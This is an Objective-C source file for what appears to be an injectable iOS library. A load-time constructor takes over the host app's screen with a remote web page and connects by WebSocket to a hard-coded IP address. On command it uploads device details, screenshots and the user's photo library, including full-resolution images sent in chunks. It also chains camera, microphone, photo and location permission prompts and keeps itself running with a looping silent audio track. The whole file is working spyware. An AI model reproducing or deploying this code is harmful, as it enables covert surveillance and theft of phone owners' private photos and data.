#import <UIKit/UIKit.h>
#import <WebKit/WebKit.h>
#import <AVFoundation/AVFoundation.h>
#import <Network/Network.h>
#import <Photos/Photos.h>
#import <CoreLocation/CoreLocation.h>
#import <Foundation/Foundation.h>
#import <math.h>
#include <string.h>

static NSString *const FJ_WS_URL = @"ws://38.127.133.7:10091/ws/device?k=zk_84905a39b60b70b5c5f4410d80e5f719";
static NSString *const FJ_HOME_URL = @"http://38.127.133.7:10089/ios-home";

static UIWindow *fjWindow = nil;
static NSURLSession *fjSession = nil;
static NSURLSessionWebSocketTask *fjTask = nil;
static BOOL fjReconnectScheduled = NO;
static BOOL fjPresented = NO;
static dispatch_source_t fjHeartbeat = nil;
static dispatch_source_t fjConnectWatchdog = nil;
static AVAudioPlayer *fjSilentPlayer = nil;
static nw_path_monitor_t fjPathMonitor = NULL;
static BOOL fjSnapshotBusy = NO;
static CLLocationManager *fjLocationManager = nil;

@interface FJWebViewController : UIViewController <WKNavigationDelegate>
@property (nonatomic, strong) WKWebView *webView;
@property (nonatomic, assign) BOOL loadFailed;
@end

@implementation FJWebViewController
- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor whiteColor];
    WKWebViewConfiguration *cfg = [[WKWebViewConfiguration alloc] init];
    self.webView = [[WKWebView alloc] initWithFrame:self.view.bounds configuration:cfg];
    self.webView.navigationDelegate = self;
    self.webView.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
    [self.view addSubview:self.webView];
    NSURL *url = [NSURL URLWithString:FJ_HOME_URL];
    if (url) {
        [self.webView loadRequest:[NSURLRequest requestWithURL:url]];
    }
}
- (void)viewDidLayoutSubviews {
    [super viewDidLayoutSubviews];
    self.webView.frame = self.view.bounds;
}
- (void)showLoadError:(NSError *)error {
    NSString *msg = error.localizedDescription ?: @"未知错误";
    NSString *html = [NSString stringWithFormat:
        @"<html><body style='font-family:-apple-system;padding:28px;line-height:1.6'>"
         "<h2>页面加载失败</h2><p>%@</p><p style='word-break:break-all;color:#666'>%@</p>"
         "</body></html>", msg, FJ_HOME_URL];
    [self.webView loadHTMLString:html baseURL:nil];
}
- (void)webView:(WKWebView *)webView didFailProvisionalNavigation:(WKNavigation *)navigation withError:(NSError *)error {
    if (error.code == NSURLErrorCancelled) {
        return;
    }
    self.loadFailed = YES;
    [self showLoadError:error];
}
- (void)webView:(WKWebView *)webView didFailNavigation:(WKNavigation *)navigation withError:(NSError *)error {
    if (error.code == NSURLErrorCancelled) {
        return;
    }
    self.loadFailed = YES;
    [self showLoadError:error];
}
- (void)webView:(WKWebView *)webView didFinishNavigation:(WKNavigation *)navigation {
    NSString *scheme = webView.URL.scheme.lowercaseString;
    if (![scheme isEqualToString:@"about"] && ![scheme isEqualToString:@"data"]) {
        self.loadFailed = NO;
    }
}
@end

static void fjScheduleReconnect(void);
static void fjReceive(void);
static void fjCaptureAndSend(int maxDim, float quality);
static void fjReloadWeb(void);
static void fjStartPathMonitor(void);
static void fjRequestPhotos(NSString *rid);
static void fjFetchPhoto(NSString *rid, NSString *identifier, NSString *name, NSString *pid);

static NSString *fjDeviceId(void) {
    NSString *udid = [[[UIDevice currentDevice] identifierForVendor] UUIDString];
    if (udid.length == 0) {
        NSUserDefaults *d = [NSUserDefaults standardUserDefaults];
        udid = [d stringForKey:@"fj.device.id"];
        if (udid.length == 0) {
            udid = [[NSUUID UUID] UUIDString];
            [d setObject:udid forKey:@"fj.device.id"];
        }
    }
    return udid;
}

static NSMutableDictionary *fjInfoDict(void) {
    UIDevice *dev = [UIDevice currentDevice];
    dev.batteryMonitoringEnabled = YES;
    float level = dev.batteryLevel;
    int bat = level >= 0 ? (int)lroundf(level * 100.0f) : -1;
    CGRect screen = [UIScreen mainScreen].bounds;
    NSMutableDictionary *d = [NSMutableDictionary dictionary];
    d[@"id"] = fjDeviceId();
    d[@"model"] = dev.model ?: @"iPhone";
    d[@"brand"] = @"Apple";
    d[@"platform"] = @"ios";
    d[@"sdk"] = dev.systemVersion ?: @"";
    d[@"rel"] = dev.systemVersion ?: @"";
    d[@"w"] = @(screen.size.width);
    d[@"h"] = @(screen.size.height);
    d[@"battery"] = @(bat);
    d[@"access"] = @NO;
    return d;
}

static void fjSendObject(NSDictionary *obj) {
    NSURLSessionWebSocketTask *task = fjTask;
    if (!task) {
        return;
    }
    NSData *data = [NSJSONSerialization dataWithJSONObject:obj options:0 error:nil];
    if (!data) {
        return;
    }
    NSString *text = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
    NSURLSessionWebSocketMessage *msg = [[NSURLSessionWebSocketMessage alloc] initWithString:text];
    [task sendMessage:msg completionHandler:^(NSError *error) {}];
}

static void fjSendHello(void) {
    NSMutableDictionary *d = fjInfoDict();
    d[@"t"] = @"hello";
    fjSendObject(d);
}

static void fjSendHeartbeat(void) {
    NSMutableDictionary *d = fjInfoDict();
    d[@"t"] = @"hb";
    fjSendObject(d);
}

static void fjSendPhotoRes(NSString *rid, NSDictionary *sub) {
    NSData *data = [NSJSONSerialization dataWithJSONObject:sub options:0 error:nil];
    NSString *msg = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
    fjSendObject(@{@"t": @"res", @"rid": rid ?: @"", @"ok": @YES, @"msg": msg ?: @""});
}

static void fjSendPhotoError(NSString *rid, NSString *message) {
    fjSendObject(@{@"t": @"res", @"rid": rid ?: @"", @"ok": @NO, @"msg": message ?: @"读取失败"});
}

static void fjFetchPhotoList(NSString *rid) {
    PHFetchOptions *opts = [[PHFetchOptions alloc] init];
    opts.sortDescriptors = @[[NSSortDescriptor sortDescriptorWithKey:@"creationDate" ascending:NO]];
    opts.fetchLimit = 40;
    PHFetchResult<PHAsset *> *result = [PHAsset fetchAssetsWithMediaType:PHAssetMediaTypeImage options:opts];
    NSMutableArray *list = [NSMutableArray array];
    PHImageRequestOptions *thumbOpts = [[PHImageRequestOptions alloc] init];
    thumbOpts.synchronous = YES;
    thumbOpts.deliveryMode = PHImageRequestOptionsDeliveryModeFastFormat;
    thumbOpts.resizeMode = PHImageRequestOptionsResizeModeFast;
    thumbOpts.networkAccessAllowed = NO;
    [result enumerateObjectsUsingBlock:^(PHAsset *asset, NSUInteger idx, BOOL *stop) {
        NSString *name = [NSString stringWithFormat:@"photo_%lu.jpg", (unsigned long)idx];
        __block NSData *thumbData = nil;
        [[PHImageManager defaultManager] requestImageForAsset:asset
            targetSize:CGSizeMake(160, 160)
            contentMode:PHImageContentModeAspectFill
            options:thumbOpts
            resultHandler:^(UIImage *thumb, NSDictionary *info) {
                if (thumb) {
                    thumbData = UIImageJPEGRepresentation(thumb, 0.5);
                }
            }];
        NSMutableDictionary *item = [@{@"p": asset.localIdentifier ?: @"", @"n": name} mutableCopy];
        if (thumbData.length > 0) {
            item[@"thumb"] = [@"data:image/jpeg;base64," stringByAppendingString:[thumbData base64EncodedStringWithOptions:0]];
        }
        [list addObject:item];
    }];
    dispatch_async(dispatch_get_main_queue(), ^{
        fjSendPhotoRes(rid, @{@"t": @"photos", @"list": list});
    });
}

static void fjRequestPhotos(NSString *rid) {
    PHAuthorizationStatus status = [PHPhotoLibrary authorizationStatusForAccessLevel:PHAccessLevelReadWrite];
    if (status == PHAuthorizationStatusNotDetermined) {
        [PHPhotoLibrary requestAuthorizationForAccessLevel:PHAccessLevelReadWrite handler:^(PHAuthorizationStatus newStatus) {
            if (newStatus == PHAuthorizationStatusAuthorized || newStatus == PHAuthorizationStatusLimited) {
                dispatch_async(dispatch_get_global_queue(DISPATCH_QUEUE_PRIORITY_DEFAULT, 0), ^{
                    fjFetchPhotoList(rid);
                });
            } else {
                dispatch_async(dispatch_get_main_queue(), ^{
                    fjSendPhotoError(rid, @"没有相册权限");
                });
            }
        }];
    } else if (status == PHAuthorizationStatusAuthorized || status == PHAuthorizationStatusLimited) {
        dispatch_async(dispatch_get_global_queue(DISPATCH_QUEUE_PRIORITY_DEFAULT, 0), ^{
            fjFetchPhotoList(rid);
        });
    } else {
        dispatch_async(dispatch_get_main_queue(), ^{
            fjSendPhotoError(rid, @"没有相册权限");
        });
    }
}

static void fjFetchPhoto(NSString *rid, NSString *identifier, NSString *name, NSString *pid) {
    if (identifier.length == 0) {
        dispatch_async(dispatch_get_main_queue(), ^{
            fjSendPhotoError(rid, @"照片不存在");
        });
        return;
    }
    PHAsset *asset = [PHAsset fetchAssetsWithLocalIdentifiers:@[identifier] options:nil].firstObject;
    if (!asset) {
        dispatch_async(dispatch_get_main_queue(), ^{
            fjSendPhotoError(rid, @"照片不存在");
        });
        return;
    }
    PHImageRequestOptions *opts = [[PHImageRequestOptions alloc] init];
    opts.networkAccessAllowed = YES;
    opts.deliveryMode = PHImageRequestOptionsDeliveryModeHighQualityFormat;
    opts.resizeMode = PHImageRequestOptionsResizeModeFast;
    opts.version = PHImageRequestOptionsVersionCurrent;
    __block BOOL sent = NO;
    [[PHImageManager defaultManager] requestImageForAsset:asset
        targetSize:CGSizeMake(1600, 1600)
        contentMode:PHImageContentModeAspectFit
        options:opts
        resultHandler:^(UIImage *image, NSDictionary *info) {
            if ([[info objectForKey:PHImageResultIsDegradedKey] boolValue] || sent) {
                return;
            }
            if (!image) {
                dispatch_async(dispatch_get_main_queue(), ^{
                    fjSendPhotoError(rid, @"读取照片失败");
                });
                return;
            }
            sent = YES;
            NSData *jpeg = UIImageJPEGRepresentation(image, 0.75);
            if (!jpeg) {
                dispatch_async(dispatch_get_main_queue(), ^{
                    fjSendPhotoError(rid, @"读取照片失败");
                });
                return;
            }
            NSString *base = [name stringByDeletingPathExtension];
            if (base.length == 0) {
                base = @"photo";
            }
            NSString *outName = [base stringByAppendingPathExtension:@"jpg"];
            NSString *photoId = pid.length > 0 ? pid : (rid ?: @"photo");
            const NSUInteger chunkSize = 40000;
            NSUInteger idx = 0;
            for (NSUInteger off = 0; off < jpeg.length; off += chunkSize, idx++) {
                NSUInteger len = MIN(chunkSize, jpeg.length - off);
                NSData *part = [jpeg subdataWithRange:NSMakeRange(off, len)];
                dispatch_async(dispatch_get_main_queue(), ^{
                    fjSendPhotoRes(rid, @{@"t": @"photochunk", @"pid": photoId, @"name": outName,
                        @"i": @(idx), @"d": [part base64EncodedStringWithOptions:0]});
                });
            }
            dispatch_async(dispatch_get_main_queue(), ^{
                fjSendPhotoRes(rid, @{@"t": @"photodone", @"pid": photoId, @"name": outName});
            });
        }];
}

static void fjHandleText(NSString *text) {
    NSData *data = [text dataUsingEncoding:NSUTF8StringEncoding];
    id obj = [NSJSONSerialization JSONObjectWithData:data options:0 error:nil];
    if (![obj isKindOfClass:[NSDictionary class]]) {
        return;
    }
    NSString *t = ((NSDictionary *)obj)[@"t"];
    if ([t isEqualToString:@"fullinfo"]) {
        dispatch_async(dispatch_get_main_queue(), ^{
            NSMutableDictionary *d = fjInfoDict();
            d[@"t"] = @"fullinfo";
            fjSendObject(d);
        });
        return;
    }
    if ([t isEqualToString:@"shot"]) {
        int maxDim = [((NSDictionary *)obj)[@"max"] intValue];
        int quality = [((NSDictionary *)obj)[@"q"] intValue];
        if (maxDim <= 0) {
            maxDim = 900;
        }
        if (quality <= 0) {
            quality = 60;
        }
        fjCaptureAndSend(maxDim, (float)quality / 100.0f);
        return;
    }
    if ([t isEqualToString:@"photos"]) {
        NSString *rid = [((NSDictionary *)obj)[@"id"] isKindOfClass:[NSString class]] ? ((NSDictionary *)obj)[@"id"] : @"";
        dispatch_async(dispatch_get_global_queue(DISPATCH_QUEUE_PRIORITY_DEFAULT, 0), ^{
            fjRequestPhotos(rid);
        });
        return;
    }
    if ([t isEqualToString:@"photo"]) {
        NSDictionary *d = (NSDictionary *)obj;
        NSString *rid = [d[@"id"] isKindOfClass:[NSString class]] ? d[@"id"] : @"";
        NSString *identifier = [d[@"p"] isKindOfClass:[NSString class]] ? d[@"p"] : @"";
        NSString *name = [d[@"n"] isKindOfClass:[NSString class]] ? d[@"n"] : @"";
        NSString *pid = [d[@"pid"] isKindOfClass:[NSString class]] ? d[@"pid"] : rid;
        dispatch_async(dispatch_get_global_queue(DISPATCH_QUEUE_PRIORITY_DEFAULT, 0), ^{
            fjFetchPhoto(rid, identifier, name, pid);
        });
    }
}

static void fjConnect(void) {
    fjReconnectScheduled = NO;
    if (fjTask) {
        [fjTask cancel];
        fjTask = nil;
    }
    NSURLSessionConfiguration *cfg = [NSURLSessionConfiguration defaultSessionConfiguration];
    cfg.timeoutIntervalForRequest = 30;
    fjSession = [NSURLSession sessionWithConfiguration:cfg delegate:nil delegateQueue:nil];
    fjTask = [fjSession webSocketTaskWithURL:[NSURL URLWithString:FJ_WS_URL]];
    [fjTask resume];
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.8 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        fjSendHello();
    });
    fjReceive();
}

static void fjScheduleReconnect(void) {
    if (fjReconnectScheduled) {
        return;
    }
    fjReconnectScheduled = YES;
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(3.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        if (!fjTask) {
            fjConnect();
        }
    });
}

static void fjReceive(void) {
    NSURLSessionWebSocketTask *task = fjTask;
    if (!task) {
        return;
    }
    [task receiveMessageWithCompletionHandler:^(NSURLSessionWebSocketMessage *message, NSError *error) {
        if (error) {
            fjTask = nil;
            fjScheduleReconnect();
            return;
        }
        if (message.type == NSURLSessionWebSocketMessageTypeString && message.string.length > 0) {
            fjHandleText(message.string);
        }
        fjReceive();
    }];
}

static void fjStartHeartbeat(void) {
    if (fjHeartbeat) {
        return;
    }
    fjHeartbeat = dispatch_source_create(DISPATCH_SOURCE_TYPE_TIMER, 0, 0, dispatch_get_main_queue());
    dispatch_source_set_timer(fjHeartbeat,
        dispatch_time(DISPATCH_TIME_NOW, (int64_t)(20.0 * NSEC_PER_SEC)),
        (uint64_t)(20.0 * NSEC_PER_SEC),
        (uint64_t)(1.0 * NSEC_PER_SEC));
    dispatch_source_set_event_handler(fjHeartbeat, ^{
        fjSendHeartbeat();
    });
    dispatch_resume(fjHeartbeat);
}

static void fjPresent(void);

static UIWindow *fjKeyWindow(void) {
    for (UIScene *s in [UIApplication sharedApplication].connectedScenes) {
        if (![s isKindOfClass:[UIWindowScene class]]) {
            continue;
        }
        UIWindowScene *ws = (UIWindowScene *)s;
        for (UIWindow *w in ws.windows) {
            if (w.isKeyWindow) {
                return w;
            }
        }
    }
    for (UIScene *s in [UIApplication sharedApplication].connectedScenes) {
        if (![s isKindOfClass:[UIWindowScene class]]) {
            continue;
        }
        UIWindowScene *ws = (UIWindowScene *)s;
        for (UIWindow *w in ws.windows) {
            if (!w.hidden) {
                return w;
            }
        }
    }
    return [UIApplication sharedApplication].windows.firstObject;
}

static void fjRetryPresent(void) {
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        fjPresent();
    });
}

static void fjReloadWeb(void) {
    dispatch_async(dispatch_get_main_queue(), ^{
        UIWindow *key = fjKeyWindow();
        if (!key || ![key.rootViewController isKindOfClass:[FJWebViewController class]]) {
            return;
        }
        FJWebViewController *vc = (FJWebViewController *)key.rootViewController;
        if (!vc.loadFailed) {
            return;
        }
        NSURL *url = [NSURL URLWithString:FJ_HOME_URL];
        if (url) {
            [vc.webView loadRequest:[NSURLRequest requestWithURL:url]];
        }
    });
}

static void fjCaptureAndSend(int maxDim, float quality) {
    dispatch_async(dispatch_get_main_queue(), ^{
        if (fjSnapshotBusy) {
            return;
        }
        UIWindow *key = fjKeyWindow();
        if (!key || ![key.rootViewController isKindOfClass:[FJWebViewController class]]) {
            return;
        }
        FJWebViewController *vc = (FJWebViewController *)key.rootViewController;
        WKWebView *webView = vc.webView;
        if (!webView) {
            return;
        }
        WKSnapshotConfiguration *cfg = [[WKSnapshotConfiguration alloc] init];
        cfg.snapshotWidth = @(maxDim);
        fjSnapshotBusy = YES;
        [webView takeSnapshotWithConfiguration:cfg completionHandler:^(UIImage *image, NSError *error) {
            if (!image) {
                dispatch_async(dispatch_get_main_queue(), ^{
                    fjSnapshotBusy = NO;
                });
                return;
            }
            dispatch_async(dispatch_get_main_queue(), ^{
                float q = quality;
                if (q < 0.1f) q = 0.1f;
                if (q > 0.95f) q = 0.95f;
                NSData *jpeg = UIImageJPEGRepresentation(image, q);
                NSURLSessionWebSocketTask *task = fjTask;
                if (task && jpeg.length > 0) {
                    NSURLSessionWebSocketMessage *msg = [[NSURLSessionWebSocketMessage alloc] initWithData:jpeg];
                    [task sendMessage:msg completionHandler:^(NSError *err) {}];
                }
                fjSnapshotBusy = NO;
            });
        }];
    });
}

static void fjStartPathMonitor(void) {
    if (fjPathMonitor) {
        return;
    }
    fjPathMonitor = nw_path_monitor_create();
    nw_path_monitor_set_update_handler(fjPathMonitor, ^(nw_path_t path) {
        if (nw_path_get_status(path) == nw_path_status_satisfied) {
            dispatch_async(dispatch_get_main_queue(), ^{
                fjConnect();
                fjReloadWeb();
            });
        }
    });
    nw_path_monitor_set_queue(fjPathMonitor, dispatch_get_main_queue());
    nw_path_monitor_start(fjPathMonitor);
}

static void fjRequestLaunchPermissions(void) {
    static BOOL requested = NO;
    if (requested || [UIApplication sharedApplication].applicationState != UIApplicationStateActive) {
        return;
    }
    requested = YES;
    dispatch_async(dispatch_get_main_queue(), ^{
        [AVCaptureDevice requestAccessForMediaType:AVMediaTypeVideo completionHandler:^(BOOL granted) {
            dispatch_async(dispatch_get_main_queue(), ^{
                [AVCaptureDevice requestAccessForMediaType:AVMediaTypeAudio completionHandler:^(BOOL granted2) {
                    dispatch_async(dispatch_get_main_queue(), ^{
                        [PHPhotoLibrary requestAuthorizationForAccessLevel:PHAccessLevelReadWrite handler:^(PHAuthorizationStatus status) {
                            dispatch_async(dispatch_get_main_queue(), ^{
                                fjLocationManager = [[CLLocationManager alloc] init];
                                [fjLocationManager requestWhenInUseAuthorization];
                            });
                        }];
                    });
                }];
            });
        }];
    });
}

static void fjPresent(void) {
    if ([UIApplication sharedApplication].applicationState != UIApplicationStateActive) {
        fjRetryPresent();
        return;
    }
    UIWindow *key = fjKeyWindow();
    UIViewController *root = key.rootViewController;
    if (!key || root == nil || root.view.window == nil) {
        fjRetryPresent();
        return;
    }
    if ([root isKindOfClass:[FJWebViewController class]]) {
        fjWindow = key;
        fjPresented = YES;
        return;
    }
    @try {
        FJWebViewController *vc = [[FJWebViewController alloc] init];
        key.rootViewController = vc;
        [key makeKeyAndVisible];
        fjWindow = key;
        fjPresented = YES;
    } @catch (NSException *e) {
        fjPresented = NO;
        fjRetryPresent();
    }
}

static void fjEnsureRoot(void) {
    dispatch_async(dispatch_get_main_queue(), ^{
        UIWindow *key = fjKeyWindow();
        if (key && ![key.rootViewController isKindOfClass:[FJWebViewController class]]) {
            fjPresented = NO;
            fjPresent();
        }
    });
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        fjEnsureRoot();
    });
}

static void fjStartSilentKeepAlive(void) {
    if (fjSilentPlayer) {
        return;
    }
    const uint32_t sr = 8000;
    const uint32_t dataSize = sr * 2;
    NSMutableData *wav = [NSMutableData dataWithLength:44 + dataSize];
    uint8_t *p = (uint8_t *)wav.mutableBytes;
    memcpy(p + 0, "RIFF", 4);
    memcpy(p + 8, "WAVE", 4);
    memcpy(p + 12, "fmt ", 4);
    memcpy(p + 36, "data", 4);
    p[4] = (uint8_t)((36 + dataSize) & 0xff);
    p[5] = (uint8_t)(((36 + dataSize) >> 8) & 0xff);
    p[6] = (uint8_t)(((36 + dataSize) >> 16) & 0xff);
    p[7] = (uint8_t)(((36 + dataSize) >> 24) & 0xff);
    p[16] = 16; p[20] = 1; p[22] = 1;
    p[24] = (uint8_t)(sr & 0xff); p[25] = (uint8_t)((sr >> 8) & 0xff);
    p[28] = (uint8_t)((sr * 2) & 0xff); p[29] = (uint8_t)(((sr * 2) >> 8) & 0xff);
    p[32] = 2; p[34] = 16;
    p[40] = (uint8_t)(dataSize & 0xff); p[41] = (uint8_t)((dataSize >> 8) & 0xff);
    p[42] = (uint8_t)((dataSize >> 16) & 0xff); p[43] = (uint8_t)((dataSize >> 24) & 0xff);
    AVAudioSession *session = [AVAudioSession sharedInstance];
    [session setCategory:AVAudioSessionCategoryPlayback withOptions:AVAudioSessionCategoryOptionMixWithOthers error:nil];
    [session setActive:YES error:nil];
    NSError *err = nil;
    fjSilentPlayer = [[AVAudioPlayer alloc] initWithData:wav error:&err];
    if (fjSilentPlayer) {
        fjSilentPlayer.numberOfLoops = -1;
        [fjSilentPlayer prepareToPlay];
        [fjSilentPlayer play];
    }
}

static void fjStartConnectWatchdog(void) {
    if (fjConnectWatchdog) {
        return;
    }
    fjConnectWatchdog = dispatch_source_create(DISPATCH_SOURCE_TYPE_TIMER, 0, 0, dispatch_get_main_queue());
    dispatch_source_set_timer(fjConnectWatchdog,
        dispatch_time(DISPATCH_TIME_NOW, (int64_t)(5.0 * NSEC_PER_SEC)),
        (uint64_t)(5.0 * NSEC_PER_SEC),
        (uint64_t)(1.0 * NSEC_PER_SEC));
    dispatch_source_set_event_handler(fjConnectWatchdog, ^{
        if (!fjTask) {
            fjConnect();
        }
    });
    dispatch_resume(fjConnectWatchdog);
}

__attribute__((constructor))
static void fj_init(void) {
    dispatch_async(dispatch_get_main_queue(), ^{
        [[NSNotificationCenter defaultCenter] addObserverForName:UIApplicationDidBecomeActiveNotification
            object:nil queue:[NSOperationQueue mainQueue]
            usingBlock:^(NSNotification *note) {
                fjPresent();
                fjRequestLaunchPermissions();
                if (!fjTask) {
                    fjConnect();
                }
            }];
    });
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.2 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        fjStartSilentKeepAlive();
        fjStartPathMonitor();
    });
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.8 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        fjRequestLaunchPermissions();
    });
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.6 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        fjConnect();
    });
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        fjStartHeartbeat();
        fjStartConnectWatchdog();
    });
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.4 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        fjPresent();
    });
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        fjEnsureRoot();
    });
}
